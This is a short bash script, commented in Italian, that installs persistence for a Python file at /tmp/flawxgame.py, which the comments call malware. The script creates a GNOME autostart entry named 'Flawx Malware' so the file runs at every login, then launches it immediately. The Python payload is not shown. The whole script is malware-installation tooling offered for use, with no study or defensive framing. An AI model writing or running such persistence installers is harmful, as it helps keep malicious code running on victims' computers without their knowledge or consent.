#!/bin/bash

# Percorso assoluto al tuo script Python
SCRIPT_PATH="/tmp/flawxgame.py"

# Verifica che lo script Python esista
if [ ! -f "$SCRIPT_PATH" ]; then
  echo "Errore: script Python non trovato in $SCRIPT_PATH"
  exit 1
fi

# Crea la cartella autostart se non esiste
mkdir -p ~/.config/autostart

# Crea il file .desktop per l'avvio automatico
cat > ~/.config/autostart/flawxmalware.desktop << EOL
[Desktop Entry]
Type=Application
Exec=python3 $SCRIPT_PATH
Hidden=false
NoDisplay=false
X-GNOME-Autostart-enabled=true
Name=Flawx Malware
Comment=Avvia Flawx Malware all'avvio
EOL

# Avvia subito il malware
python3 "$SCRIPT_PATH"
